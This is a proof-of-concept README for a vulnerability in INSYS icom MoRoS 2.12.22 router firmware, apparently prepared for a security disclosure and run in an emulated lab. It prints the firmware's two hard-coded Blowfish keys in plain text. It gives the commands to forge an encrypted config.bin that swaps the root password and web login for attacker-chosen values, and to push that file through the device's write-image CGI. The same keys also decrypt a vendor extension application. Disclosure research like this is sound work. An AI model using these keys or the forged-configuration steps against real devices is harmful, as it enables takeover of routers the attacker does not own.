# PoC — B06-06 INSYS icom MoRoS 2.12.22: forged `config.bin` (hard-coded Blowfish key)

Lab use only (isolated QEMU / qemu-user on the analysis server). Never point this at a device you do not own.

## 1. Unpack (Python standard library + `unsquashfs` from the conda env)

```sh
python3 -I poc/unpack.py Update_MoRoS2_MLR2_RSM_Update_2.12.22_Monitoring_2.6.3.zip _work
#   _work/rootfs            initramfs root file system of system_MoRoS_2.12.22 (xz at 0x336668 of the gunzipped kernel -> newc cpio)
#   _work/data.sq           squashfs of data_MoRoS_2.12.22 without the 64-byte uImage header -> unsquashfs -d _work/data _work/data.sq
#   _work/monitoring.bin    payload of Monitoring_2.6.3 without the 64-byte uImage header (Blowfish-encrypted extension application)
# annotated capstone listing used for the screenshots (PLT names, literal pools, GOT-relative strings):
python3 -I poc/dis.py _work/rootfs/lib/libmoros.so 0xb8f00 0xba100 > _work/dis_write_image.txt
python3 -I poc/dis.py _work/rootfs/lib/libmoros.so 0x68e98 0x68ecc        # sub_68e98, the key de-obfuscation
```

## 2. Forge the configuration archive

```sh
python3 -I poc/forge_config.py --rootfs <rootfs> --out config.bin --unicorn \
    --openssl <data>/openssl --qemu "qemu-arm -L <rootfs> -E LD_LIBRARY_PATH=<data>"
```

- de-obfuscates the two 16-byte blobs of `lib/libmoros.so` (0xd5b54 → `mu25c89wfvequ19n`, 0xd5e8c → `baicew4Esohph8Ve`) with a
  re-implementation of `sub_68e98` and, with `--unicorn`, by executing `sub_68e98` itself;
- builds `etc_flash/` from the firmware's own `/etc` and replaces `shadow` (root password, default `pwned`) and `.htpasswd`
  (web login, default `attacker` / `attacker`), adds a marker file, and keeps the device's `config_magic`;
- encrypts the tar.gz with Blowfish. Without `--openssl` the host `openssl` is used (`-bf-cbc -md md5`); with `--openssl` the
  firmware's own binary runs under `qemu-arm`. Both outputs decrypt with the firmware's `openssl` (checked by the script).

## 3. Full-system emulation (Level 1)

```sh
python3 -I poc/emu/build_lab.py --zip <Update_*.zip> --kernel <zImage-lab> --busybox <armel busybox> --data <data> --lab <lab>
cp config.bin <lab>/flash/lab/config.bin                       # optional: lets the guest decrypt it with the firmware key
python3 -I poc/emu/run_poc_vm.py --lab <lab> --out <run> --config config.bin
```

- `<zImage-lab>`: Linux 6.1.149 built with `CONFIG_OABI_COMPAT` (the firmware userland needs it) — `emulation_evidence/zImage-lab`.
- `<armel busybox>`: static `busybox-static_1.35.0-4+deb12u1+b1_armel.deb` (Debian), used only to prepare the guest and to print state.
- `init-lab.sh` fills a RAM MTD with the firmware's partitions, seeds the fresh JFFS2 config partition with the firmware's `/etc`
  (what `write_default` does) and then executes the vendor `/init`. `observe.sh` prints `/etc_flash` before/after on the serial console.
- The driver plays the attacker from the host through the forwarded LAN port (one VM, loopback only): `GET /cgi_s_index` without and
  with `insys:moros`, upload attempts, `POST type=c` to `/cgi_c_write_image`, credential checks.
- Outputs: `<run>/transcript.txt`, `console.log`, `guest_state.txt`, `run.json`, `qemu.cmd`, `*.html`. Captured run:
  `poc/emu/evidence/run5/`.

Known limitation: `cgi_c_update`'s multipart type detection answered `INVALID_IMAGE` to every synthetic upload in the lab, so the
driver falls back to staging `/tmp/update/image` in the guest with the three commands of the CGI's `c` branch
(`/cramfs/openssl bf ... -d -k <key>`, `mv`, `md5sum`) and continues through the unmodified `cgi_c_write_image`.

## 4. Component level (Level 2)

```sh
qemu-arm -L <rootfs> -E LD_LIBRARY_PATH=<data> <data>/openssl bf -in <monitoring.bin> -out monitoring.dec -d -k baicew4Esohph8Ve
# rc=0, gzip archive with app.init, app_httpd, web/... : the vendor's encrypted extension application opens with the firmware key
# (<monitoring.bin> = _work/monitoring.bin = Monitoring_2.6.3 without its 64-byte uImage header)
```

## 5. Screenshots

```sh
python3 -I poc/emu/make_shots.py --dis _work/dis_write_image.txt --run <run> --forge <forge.log> --qemu <qemu_extapp.log> --image image
```
